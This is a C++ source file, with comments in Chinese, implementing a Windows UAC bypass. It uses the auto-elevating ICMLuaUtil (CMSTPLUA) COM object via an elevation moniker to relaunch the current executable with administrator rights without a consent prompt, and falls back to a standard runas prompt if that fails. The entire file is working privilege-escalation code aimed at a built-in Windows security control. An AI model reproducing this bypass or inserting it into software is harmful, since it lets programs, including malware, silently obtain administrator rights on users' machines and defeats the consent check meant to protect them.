#include "uac_bypass.h"
#include <shlobj.h>
#include <shellapi.h>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

namespace ACMD {

// ICMLuaUtil COM 接口虚函数表定义 (CLSID_CMSTPLUA)
// CLSID: {3E5FC7F9-9A51-4367-9063-A120244FBEC7}
// IID:   {6EDD6D74-C007-4E75-B76A-E5740995E24C}
static const IID IID_ICMLuaUtil = {
    0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C }
};
static const CLSID CLSID_CMSTPLUA = {
    0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 }
};

MIDL_INTERFACE("6EDD6D74-C007-4E75-B76A-E5740995E24C")
ICMLuaUtil : public IUnknown
{
public:
    virtual HRESULT STDMETHODCALLTYPE SetRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName, LPCWSTR lpData) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName, LPWSTR* lpData) = 0;
    virtual HRESULT STDMETHODCALLTYPE DeleteRegistryStringValue(HKEY hKey, LPCWSTR lpSubKey, LPCWSTR lpValueName) = 0;
    virtual HRESULT STDMETHODCALLTYPE DeleteRegistryKey(HKEY hKey, LPCWSTR lpSubKey) = 0;
    virtual HRESULT STDMETHODCALLTYPE LaunchInfSection(LPCWSTR lpInfFile, LPCWSTR lpSectionName, DWORD dwFlags) = 0;
    virtual HRESULT STDMETHODCALLTYPE LaunchInfSectionEx(LPCWSTR lpInfFile, LPCWSTR lpSectionName, DWORD dwFlags) = 0;
    virtual HRESULT STDMETHODCALLTYPE CreateShortcut(LPCWSTR lpShortcutPath, LPCWSTR lpTarget, LPCWSTR lpArguments, LPCWSTR lpDescription, LPCWSTR lpIconPath, int iIconIndex, int nShowCmd) = 0;
    virtual HRESULT STDMETHODCALLTYPE ShellExec(
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG fMask,
        ULONG nShow
    ) = 0;
};

bool UACBypass::IsElevated() {
    BOOL isElevated = FALSE;
    HANDLE hToken = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION elevation;
        DWORD cbSize = sizeof(TOKEN_ELEVATION);
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &cbSize)) {
            isElevated = elevation.TokenIsElevated;
        }
        CloseHandle(hToken);
    }
    return isElevated != FALSE;
}

bool UACBypass::BypassViaCMLuaUtil(const std::wstring& exePath, const std::wstring& arguments) {
    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    bool coInit = SUCCEEDED(hr);

    BIND_OPTS3 bop = { 0 };
    bop.cbStruct = sizeof(bop);
    bop.dwClassContext = CLSCTX_LOCAL_SERVER;

    WCHAR clsidStr[64] = { 0 };
    StringFromGUID2(CLSID_CMSTPLUA, clsidStr, 64);
    std::wstring moniker = L"Elevation:Administrator!new:" + std::wstring(clsidStr);

    ICMLuaUtil* pCMLuaUtil = nullptr;
    hr = CoGetObject(
        moniker.c_str(),
        &bop,
        IID_ICMLuaUtil,
        reinterpret_cast<void**>(&pCMLuaUtil)
    );

    bool success = false;
    if (SUCCEEDED(hr) && pCMLuaUtil) {
        hr = pCMLuaUtil->ShellExec(
            exePath.c_str(),
            arguments.empty() ? nullptr : arguments.c_str(),
            nullptr,
            SEE_MASK_DEFAULT,
            SW_SHOWNORMAL
        );
        if (SUCCEEDED(hr)) {
            success = true;
        }
        pCMLuaUtil->Release();
    }

    if (coInit) {
        CoUninitialize();
    }
    return success;
}

bool UACBypass::ElevateAndRelaunch(const std::wstring& arguments) {
    WCHAR modulePath[MAX_PATH] = { 0 };
    GetModuleFileNameW(nullptr, modulePath, MAX_PATH);
    std::wstring exePath = modulePath;

    // 手法:ICMLuaUtil COM 对象提权(仅跳过管理员组成员的 UAC 确认弹窗)
    if (BypassViaCMLuaUtil(exePath, arguments)) {
        return true;
    }

    // 回退方案:ShellExecute runas(标准 UAC 弹窗)
    HINSTANCE hInst = ShellExecuteW(
        nullptr,
        L"runas",
        exePath.c_str(),
        arguments.empty() ? nullptr : arguments.c_str(),
        nullptr,
        SW_SHOWNORMAL
    );

    return (reinterpret_cast<INT_PTR>(hInst) > 32);
}

} // namespace ACMD
